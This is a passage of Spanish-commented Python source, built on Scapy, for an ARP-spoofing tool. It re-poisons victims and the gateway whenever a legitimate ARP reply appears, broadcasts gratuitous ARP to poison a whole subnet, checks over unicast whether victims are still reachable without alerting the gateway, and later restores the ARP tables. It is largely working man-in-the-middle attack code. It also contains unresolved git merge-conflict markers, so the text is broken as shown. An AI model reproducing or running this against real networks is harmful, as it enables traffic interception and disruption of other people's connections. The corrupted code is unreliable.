            elif p[ARP].op == 2 and mac_gw_real:  # is-at
                if p[ARP].psrc == gateway and p[ARP].hwsrc == mac_gw_real:
                    dst = p[Ether].dst if Ether in p else ""
                    with lock:
                        if dst == "ff:ff:ff:ff:ff:ff":
                            # Broadcast: re-envenenar TODAS bidireccional
                            for ip, info in targets.items():
                                pkt_v = (Ether(src=mac_src, dst=info["mac"]) /
                                         ARP(pdst=ip, hwdst=info["mac"],
                                             psrc=gateway, hwsrc=mac_src, op=2))
                                sendp(pkt_v, verbose=0, count=3)
                                pkt_g = (Ether(src=mac_src, dst=mac_gw_real) /
                                         ARP(pdst=gateway, hwdst=mac_gw_real,
                                             psrc=ip, hwsrc=mac_src, op=2))
                                sendp(pkt_g, verbose=0, count=2)
                        else:
                            # Unicast: buscar la víctima destino
                            for ip, info in targets.items():
                                if info["mac"] == dst:
                                    pkt_v = (Ether(src=mac_src, dst=dst) /
                                             ARP(pdst=ip, hwdst=dst,
                                                 psrc=gateway, hwsrc=mac_src,
                                                 op=2))
                                    sendp(pkt_v, verbose=0, count=5)
                                    pkt_g = (Ether(src=mac_src, dst=mac_gw_real) /
                                             ARP(pdst=gateway, hwdst=mac_gw_real,
                                                 psrc=ip, hwsrc=mac_src, op=2))
                                    sendp(pkt_g, verbose=0, count=3)
                                    break

                # Alguna víctima responde con su MAC real al gateway
                else:
                    src_ip = p[ARP].psrc
                    with lock:
                        if src_ip in targets:
                            info = targets[src_ip]
                            dst = p[Ether].dst if Ether in p else ""
                            if dst == mac_gw_real or dst == "ff:ff:ff:ff:ff:ff":
                                # Re-envenenar gateway
                                if mac_gw_real:
                                    pkt_g = (Ether(src=mac_src, dst=mac_gw_real) /
                                             ARP(pdst=gateway, hwdst=mac_gw_real,
                                                 psrc=src_ip, hwsrc=mac_src, op=2))
                                    sendp(pkt_g, verbose=0, count=5)
                                # Re-envenenar víctima
                                pkt_v = (Ether(src=mac_src, dst=info["mac"]) /
                                         ARP(pdst=src_ip, hwdst=info["mac"],
                                             psrc=gateway, hwsrc=mac_src, op=2))
                                sendp(pkt_v, verbose=0, count=3)

        sniff(filter="arp", prn=_react,
              stop_filter=lambda _: not _estado["arp"].is_set(), store=False)

    # ── Gratuitous ARP ────────────────────────────────────────────────
    def _enviar_garp(self, ip_gateway, mac_src, write_callback):
        """Envía un Gratuitous ARP broadcast.

        Dice a TODA la subred: "El gateway ({ip_gateway}) está en
        {mac_src}". Envenena todos los hosts de un golpe.
        Más ruidoso que unicast, pero más eficiente para multi-target.
        """
        try:
            from scapy.all import Ether, ARP, sendp
        except ImportError:
            return
        pkt = (Ether(src=mac_src, dst="ff:ff:ff:ff:ff:ff") /
               ARP(op=2,
                   psrc=ip_gateway,
                   hwsrc=mac_src,
                   pdst=ip_gateway,
                   hwdst="ff:ff:ff:ff:ff:ff"))
        sendp(pkt, verbose=0)
        write_callback("  📡 GARP broadcast → toda la subred\n")

    # ── Verificación de efectividad ───────────────────────────────────
    def _verificar_efectividad(self, ip_victima):
        """Comprueba si la víctima sigue activa en la red (broadcast).

        Envía un ARP request broadcast a la víctima. Si responde, el
        dispositivo sigue en la red. Usado en multi-target donde no
        conocemos la MAC actualizada de cada víctima.
        """
        try:
            mac = _obtener_mac(ip_victima, intentos=1)
            return mac is not None
        except Exception:
            return False

    def _verificar_efectividad_unicast(self, ip_victima, mac_victima):
        """Comprueba si la víctima sigue activa usando unicast directo.

        A diferencia de _verificar_efectividad (broadcast), esta versión
        envía el ARP request directamente a la MAC de la víctima en vez
        de a ff:ff:ff:ff:ff:ff. Esto evita que el gateway vea la
        petición y responda con su MAC real, lo cual podría deshacer
        parcialmente el envenenamiento.
        """
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        try:
            from scapy.all import Ether, ARP, srp
            pkt = (Ether(dst=mac_victima) /
                   ARP(pdst=ip_victima, op=1))
<<<<<<< HEAD
            kwargs = {"timeout": 1.2, "verbose": 0, "retry": 0}
            if active_iface:
                kwargs["iface"] = active_iface
            ans, _ = srp(pkt, **kwargs)
=======
            ans, _ = srp(pkt, timeout=1.5, verbose=0, retry=0)
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            return len(ans) > 0
        except Exception:
            return False

<<<<<<< HEAD
    def _restore_arp(self, ip_target, gateway, mac_obj, mac_gw_real, active_iface=None, write_callback=None):
        """Restaura la tabla ARP de la víctima Y del gateway al valor legítimo con Burst Smoothing."""
        try:
            from scapy.all import Ether, ARP, Padding, sendp
        except ImportError:
            return

        if write_callback:
            write_callback(f"⟳ Restaurando ARP ({ip_target})...\n")

        mac_gw = mac_gw_real or _obtener_mac(gateway)
        if mac_obj and mac_gw:
            # Restaurar víctima: el gateway está en su MAC legítima
            rest_v = (Ether(src=mac_gw, dst=mac_obj) /
                      ARP(pdst=ip_target, hwdst=mac_obj,
                          psrc=gateway, hwsrc=mac_gw, op=2) /
                      Padding(load=b'\x00' * 18))

            # Restaurar gateway: la víctima está en su MAC legítima
            rest_g = (Ether(src=mac_obj, dst=mac_gw) /
                      ARP(pdst=gateway, hwdst=mac_gw,
                          psrc=ip_target, hwsrc=mac_obj, op=2) /
                      Padding(load=b'\x00' * 18))

            for _ in range(4):
                sendp(rest_v, iface=active_iface, verbose=0)
                sendp(rest_g, iface=active_iface, verbose=0)
                time.sleep(0.05)

            if write_callback:
                write_callback("✔ Tablas ARP restauradas legítimamente.\n")
            self.logger.log(f"[ARP] Tablas ARP restauradas ({ip_target} y gateway).", "ok")
        else:
            if write_callback:
                write_callback("⚠ Restauración parcial (no se resolvió MAC de gateway).\n")
=======
    # ── Restauración ARP BIDIRECCIONAL ────────────────────────────────
    def _restore_arp(self, ip_target, gateway, mac_obj, mac_gw_real, write_callback):
        """Restaura la tabla ARP de la víctima Y del gateway al valor legítimo."""
        try:
            from scapy.all import Ether, ARP, sendp
        except ImportError:
            return

        write_callback("⟳ Restaurando ARP...\n")

        # Obtener la MAC real del gateway (si no la tenemos ya)
        mac_gw = mac_gw_real or _obtener_mac(gateway)
        if mac_obj and mac_gw:
            # Restaurar víctima: "El gateway está en su MAC real"
            rest_v = (Ether(src=mac_gw, dst=mac_obj) /
                      ARP(pdst=ip_target, hwdst=mac_obj,
                          psrc=gateway, hwsrc=mac_gw, op=2))

            # Restaurar gateway: "La víctima está en su MAC real"
            rest_g = (Ether(src=mac_obj, dst=mac_gw) /
                      ARP(pdst=gateway, hwdst=mac_gw,
                          psrc=ip_target, hwsrc=mac_obj, op=2))

            sendp(rest_v, count=8, verbose=0)
            sendp(rest_g, count=8, verbose=0)
            write_callback("✔ Tablas ARP restauradas (víctima + gateway).\n")
            self.logger.log("[ARP] Tablas ARP restauradas (bidireccional).", "ok")
        else:
            write_callback("⚠ Restauración parcial (no se pudo resolver MAC del gateway).\n")
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            self.logger.log("[ARP] Restauración parcial.", "warn")
